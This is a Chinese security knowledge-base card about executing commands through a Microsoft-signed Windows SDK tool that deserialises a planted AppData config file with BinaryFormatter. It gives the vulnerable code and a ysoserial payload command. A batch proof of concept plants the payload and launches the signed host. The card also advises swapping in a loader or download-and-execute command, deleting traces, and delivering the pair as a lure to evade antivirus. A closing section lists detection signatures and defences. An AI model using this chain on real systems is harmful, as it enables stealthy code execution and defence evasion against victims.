---
id: web-dotnet-deser-visualuiaverify-native-appdata-config-binaryformatter
title: 微软签名 SDK 工具 VisualUiaVerifyNative 启动即 BinaryFormatter 反序列化 AppData 配置文件：写 ysoserial TFRP 载荷借签名进程执行命令
type: scenario
domain: web
path: web/dotnet/deserialization
technique: visualuiaverify-native-appdata-config-binaryformatter-signed-process
tags:
- dotnet
- deserialization
- binaryformatter
- ysoserial
- textformattingrunproperties
- signed-binary
- defense-evasion
- windows
- appdata
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1161
  verified_at: '2026-12-13T14:03:40+08:00'
  notes: 已对照原文与图01-04核对：MainWindow 构造函数首调 ApplicationStateDeserialize、BinaryFormatter.Deserialize 读取 GetFolderPath(ApplicationData)+uiverify.config，实际落盘 AppData 根下 Roaminguiverify.config（图03）与卡片路径细节一致；ysoserial TFRP 载荷内 ObjectDataProvider/Process.Start cmd /c notepad（图02）与运行 Sharp4VerifyNative.exe 拉起记事本（图04）一致；签名白名单工具滥用定性成立；未复测。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-visualuiaverify-native-appdata-config-binaryformatter/
draft: false
kb_aliases:
- Sharp4VerifyNative
- VisualUiaVerifyNative
- uiverify.config 反序列化
- Roaminguiverify.config
- 微软签名白名单工具
- TextFormattingRunProperties 配置文件
- 借签名进程执行
- AppData 配置文件反序列化
---

## 一句话结论

Windows SDK 自带的 VisualUiaVerifyNative.exe（Microsoft UI Automation 测试工具，带微软数字签名）在 `MainWindow` 构造函数里先调用 `ApplicationStateDeserialize()`，用 `BinaryFormatter.Deserialize` 反序列化用户可写的 `<AppData>\Roaminguiverify.config`（代码为 `GetFolderPath(ApplicationData) + "uiverify.config"`，缺目录分隔符，文件实际落在 AppData 根目录）且没有类型白名单；把 ysoserial 生成的 BinaryFormatter/TextFormattingRunProperties 载荷写到该路径，再运行这个签名 exe（或改名包装后的副本），载荷即在微软签名进程内反序列化执行任意命令，从杀软视角看属于白名单程序。

## 原理

- **入口链**：`Main` → `new MainWindow(args)`；`MainWindow` 构造函数第一行就是 `this.ApplicationStateDeserialize()`：
  ```csharp
  this._configFile = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData) + "uiverify.config";
  if (File.Exists(this._configFile)) {
      Stream stream = File.Open(this._configFile, FileMode.Open);
      BinaryFormatter binaryFormatter = new BinaryFormatter();
      this._applicationState = (ApplicationState)binaryFormatter.Deserialize(stream);
  }
  ```
  只要文件存在就反序列化，没有任何 SerializationBinder、类型白名单或签名校验。
- **路径细节（容易写错）**：`GetFolderPath(ApplicationData)` 返回的路径不带结尾反斜杠，直接拼 `"uiverify.config"` 得到的是 `C:\Users\<用户>\AppData\Roaminguiverify.config`——即 AppData 根目录下一个名为 `Roaminguiverify.config` 的文件，而不是 `AppData\Roaming\uiverify.config`。投放时必须按这个“错误拼接”后的真实路径落盘，否则不会被读取。
- **为什么落到这里就能执行**：`BinaryFormatter` 按流中嵌入的程序集/类型名实例化对象，ysoserial 的 `TextFormattingRunProperties` gadget 在反序列化时通过 XAML `ObjectDataProvider` 调用 `Process.Start`；本例最终以 `cmd /c notepad` 作为 `FileName=cmd`、`Arguments=/c notepad` 执行。整个过程不需要在磁盘上放任何可执行载荷，恶意内容只是一个 `.config` 数据文件。
- **为什么能绕过防护**：程序映像来自 Windows SDK（`Windows Kits\10\bin\<ver>\x64\UIAVerify`），带有效的微软数字签名，按签名/信誉策略常被 AV 放行；攻击面被拆分到“签名宿主进程 + 用户可写数据文件”。这类手法属于签名二进制代理执行/白名单工具滥用：签名本身只证明文件来源，不证明其读取的数据安全。
- **局限**：仍可能被基于行为（签名进程拉起 cmd/notepad、写入序列化数据类型标记）或对 ysoserial 特征/hash 的检测拦截；目标机器需要存在该 SDK 工具（或攻击者自带副本），且当前用户对 AppData 根目录有写权限（普通用户默认满足）。

## 触发条件

- 目标或攻击者投放的目录中存在 VisualUiaVerifyNative.exe（Windows SDK 的 UIAVerify 组件，或改名后的 Sharp4VerifyNative.exe 副本），.NET Framework 可正常运行。
- 攻击者可写入 `%AppData%\Roaminguiverify.config`（普通用户对自身 AppData 可写）。
- 能诱使目标用户、计划任务或包装程序启动该 exe（启动即触发，无需其他交互）。
- 进程未被 WDAC/AppLocker 按路径或发布者规则禁止，AV 未对该签名进程的异常子进程做行为拦截。

## 利用步骤

1. 确认工具存在：检查 `C:\Program Files (x86)\Windows Kits\10\bin\<版本>\x64\UIAVerify\VisualUiaVerifyNative.exe`（或攻击者携带的同签名副本）。
2. 用 ysoserial 生成 BinaryFormatter 载荷：`ysoserial.exe -f BinaryFormatter -g TextFormattingRunProperties -o raw -c "notepad" > Roaminguiverify.config`。
3. 把文件写到当前用户 AppData 根目录：`C:\Users\<用户>\AppData\Roaminguiverify.config`（注意不是 Roaming 子目录）。
4. 运行 `VisualUiaVerifyNative.exe`（或 Sharp4VerifyNative.exe）：`MainWindow` 构造先反序列化该文件，`notepad` 被拉起，证明命令执行。
5. 实战把 `-c` 参数换成加载器/下载执行命令，或改用其它 BinaryFormatter gadget（TFRP 依赖 .NET Framework 与对应程序集）；执行后删除 config 文件清理痕迹。
6. 投递层可把“签名 exe + config”打包成压缩包/快捷方式诱导点击；工具改名不改签名效力，但会改变文件 hash（若 AV 仅信任原始 hash 则需评估）。

## PoC

```bat
:: 1) 生成 BinaryFormatter 载荷（TextFormattingRunProperties gadget）
ysoserial.exe -f BinaryFormatter -g TextFormattingRunProperties -o raw -c "notepad" > Roaminguiverify.config

:: 2) 放置到错误拼接得到的真实路径（AppData 根目录，文件名即 Roaminguiverify.config）
copy Roaminguiverify.config "%APPDATA%\..\Roaminguiverify.config"

:: 3) 启动签名宿主，载荷在 MainWindow 构造阶段反序列化执行
VisualUiaVerifyNative.exe
```

序列化载荷内部结构（img02 等价形态）：`TextFormattingRunProperties` 的 XAML 中嵌入 `ObjectDataProvider`，`MethodName="Start"`、`FileName="cmd"`、`StartInfo.Arguments="/c notepad"`。

## 变体与关联

- 同类“签名 Windows 程序 + 用户可写配置文件 + BinaryFormatter”链：[[pentest-privilege-escalation-eventvwr-recentviews-binaryformatter-uac-bypass]]（Event Viewer RecentViews，auto-elevate 还能提权，本卡是无提权、纯签名进程执行/免杀形态）；[[pentest-c2-appdomainmanager-hijack-signed-dotnet-edr-bypass]]（劫持签名 .NET 进程的 app.config 执行代码）。
- 同一 gadget 家族：TextFormattingRunProperties 在 ysoserial 中可作为 BinaryFormatter 的通用命令执行 gadget，常出现在 .NET 反序列化入口（见 web/dotnet/deserialization 其他卡）。
- 变体：其它自带“读 AppData/ProgramData 配置并用 BinaryFormatter/LosFormatter 反序列化”的 SDK/测试工具都可用同一思路审计与利用；用 Process Monitor 监控 `Process'\\'CreateFile` 的 `.config` 读取即可盘点候选。
- 边界：工具被卸载/不存在、AppData 不可写、进程被 WDAC/AppLocker 发布者规则拦截、或 .NET 版本不支持该 gadget 时链断。

## 检测与防御

- 资产:移除终端上不需要的 Windows SDK/UIAVerify 测试工具；用 WDAC/AppLocker 对 `VisualUiaVerifyNative.exe` 按路径与发布者统一拦截，而不是只信任“微软签名”。
- 检测:监控 `%AppData%` 根目录出现二进制内容的 `*.config`（尤其 `Roaminguiverify.config`）；签名进程异常拉起 `cmd`/`powershell`/`notepad` 等子进程；文件含 `BinaryFormatter` 序列化头 `AAEAAAD/////`、`TextFormattingRunProperties`、`ObjectDataProvider`/`XamlReader` 特征；计划任务/快捷方式指向 AppData 中的签名 exe。
- 防御:对 .NET 反序列化入口启用 SerializationBinder 类型白名单（本工具无此保护，只能靠外围）；开启 AMSI/ETW 与 EDR 对进程血缘和命令行审计；签名校验应结合文件路径/信誉与行为，签名白名单不能作为执行放行依据。
